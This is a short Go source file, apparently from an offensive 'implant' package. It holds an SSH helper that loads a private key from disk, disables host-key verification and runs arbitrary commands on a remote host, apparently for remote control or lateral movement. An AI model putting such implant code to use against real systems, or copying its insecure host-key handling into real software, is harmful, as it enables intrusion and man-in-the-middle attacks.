package implant

import (
	"fmt"
	"os"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)




func sshExec(hostPort, user, keyPath, command string) (string, error) {
	if !strings.Contains(hostPort, ":") {
		hostPort = hostPort + ":22"
	}

	keyBytes, err := readFileLimited(keyPath, 1<<20)
	if err != nil {
		return "", fmt.Errorf("sshexec: read key: %w", err)
	}

	signer, err := ssh.ParsePrivateKey(keyBytes)
	if err != nil {
		return "", fmt.Errorf("sshexec: parse key %s: %w", keyPath, err)
	}

	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.PublicKeys(signer)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         10 * time.Second,
	}

	client, err := ssh.Dial("tcp", hostPort, cfg)
	if err != nil {
		return "", fmt.Errorf("sshexec: dial %s: %w", hostPort, err)
	}
	defer client.Close()

	session, err := client.NewSession()
	if err != nil {
		return "", fmt.Errorf("sshexec: session: %w", err)
	}
	defer session.Close()

	out, err := session.CombinedOutput(command)
	if err != nil {
		if len(out) > 0 {
			return string(out), fmt.Errorf("sshexec: %v (partial output above)", err)
		}
		return "", fmt.Errorf("sshexec: %w", err)
	}
	return fmt.Sprintf("%s@%s$\n%s", user, hostPort, string(out)), nil
}


func readFileLimited(path string, max int64) ([]byte, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	buf := make([]byte, max)
	n, err := f.Read(buf)
	if err != nil && n == 0 {
		return nil, err
	}
	return buf[:n], nil
}
